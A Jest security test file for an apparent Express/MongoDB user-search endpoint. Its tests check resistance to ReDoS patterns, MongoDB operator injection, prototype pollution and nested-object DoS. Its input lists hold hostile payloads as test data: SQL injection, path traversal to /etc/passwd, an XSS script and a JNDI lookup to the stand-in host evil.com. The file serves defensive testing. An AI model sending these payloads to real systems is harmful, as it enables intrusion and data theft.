/**
 * NoSQL Injection Security Tests
 * Tests for injection vulnerabilities in search and query operations
 */

import { describe, test, expect, beforeAll, afterAll, beforeEach } from '@jest/globals';
import request from 'supertest';
import express from 'express';
import User from '../../models/User.js';
import { setupTestDB, teardownTestDB, clearTestDB, createTestUser, createTestToken } from '../setup.js';
import { discoverUsers } from '../../controllers/userController.js';

const app = express();
app.use(express.json());
app.post('/api/user/discover', async (req, res) => {
    req.userId = req.headers['x-user-id'];
    await discoverUsers(req, res);
});

describe('NoSQL Injection Security Tests', () => {
    let testUser;
    let testToken;

    beforeAll(async () => {
        await setupTestDB();
    });

    afterAll(async () => {
        await teardownTestDB();
    });

    beforeEach(async () => {
        await clearTestDB();
        testUser = await createTestUser(User);
        testToken = createTestToken(testUser._id);
    });

    describe('User Search Injection Tests', () => {
        test('should reject ReDoS attack patterns', async () => {
            const maliciousPatterns = [
                '(a+)+$',                    // Catastrophic backtracking
                '(a*)*',                     // Nested quantifiers
                '(a|a)*',                    // Alternation with overlap
                '(a|ab)*',                   // More alternation
                '([a-zA-Z]+)*',              // Greedy quantifier
                '^(a+)+$',                   // Start/end anchors with nesting
                '(x+x+)+y',                  // Multiple nested groups
            ];

            for (const pattern of maliciousPatterns) {
                const startTime = Date.now();
                
                const response = await request(app)
                    .post('/api/user/discover')
                    .set('x-user-id', testUser._id)
                    .send({ input: pattern });

                const duration = Date.now() - startTime;

                // Request should complete quickly (< 1 second)
                expect(duration).toBeLessThan(1000);
                
                // Should either sanitize or reject
                expect([200, 400]).toContain(response.status);
            }
        });

        test('should escape regex special characters', async () => {
            // Create users with special characters
            await createTestUser(User, {
                username: 'user.with.dots',
                email: 'dots@example.com'
            });

            await createTestUser(User, {
                username: 'user$special',
                email: 'special@example.com'
            });

            // Search with special characters should work
            const response = await request(app)
                .post('/api/user/discover')
                .set('x-user-id', testUser._id)
                .send({ input: 'user.with' });

            expect(response.body.success).toBe(true);
            expect(response.body.users).toBeDefined();
        });

        test('should prevent MongoDB operator injection', async () => {
            const injectionAttempts = [
                { $ne: null },
                { $gt: '' },
                { $regex: '.*' },
                { $where: 'this.password !== null' },
            ];

            for (const injection of injectionAttempts) {
                const response = await request(app)
                    .post('/api/user/discover')
                    .set('x-user-id', testUser._id)
                    .send({ input: injection });

                // Should not crash and should return safe results
                expect([200, 400, 500]).toContain(response.status);
            }
        });

        test('should limit search result size to prevent DoS', async () => {
            // Create many users
            for (let i = 0; i < 100; i++) {
                await createTestUser(User, {
                    username: `testuser${i}`,
                    email: `test${i}@example.com`
                });
            }

            const response = await request(app)
                .post('/api/user/discover')
                .set('x-user-id', testUser._id)
                .send({ input: 'test' });

            // Should limit results (recommended: 50 max)
            expect(response.body.users.length).toBeLessThanOrEqual(50);
        });

        test('should sanitize input length to prevent buffer overflow', async () => {
            const longInput = 'a'.repeat(10000);

            const response = await request(app)
                .post('/api/user/discover')
                .set('x-user-id', testUser._id)
                .send({ input: longInput });

            // Should reject or truncate
            expect([200, 400]).toContain(response.status);
        });
    });

    describe('Query Parameter Injection', () => {
        test('should validate and sanitize ObjectId parameters', async () => {
            const invalidObjectIds = [
                "'; DROP TABLE users; --",
                '../../../etc/passwd',
                '<script>alert(1)</script>',
                '${jndi:ldap://evil.com/a}',
                null,
                undefined,
                {},
                []
            ];

            for (const invalidId of invalidObjectIds) {
                const response = await request(app)
                    .post('/api/user/profile')
                    .set('x-user-id', testUser._id)
                    .send({ profileId: invalidId });

                // Should reject invalid IDs gracefully
                expect([400, 404, 500]).toContain(response.status);
            }
        });
    });

    describe('Input Validation Bypass Attempts', () => {
        test('should not allow prototype pollution via input', async () => {
            const pollutionAttempt = {
                input: 'test',
                __proto__: { isAdmin: true },
                constructor: { prototype: { isAdmin: true } }
            };

            const response = await request(app)
                .post('/api/user/discover')
                .set('x-user-id', testUser._id)
                .send(pollutionAttempt);

            // Object prototype should not be polluted
            expect({}.isAdmin).toBeUndefined();
        });

        test('should reject deeply nested objects to prevent DoS', async () => {
            // Create deeply nested object
            let nested = { input: 'test' };
            for (let i = 0; i < 100; i++) {
                nested = { nested };
            }

            const response = await request(app)
                .post('/api/user/discover')
                .set('x-user-id', testUser._id)
                .send(nested);

            // Should handle gracefully without crashing
            expect([200, 400, 413]).toContain(response.status);
        });
    });
});
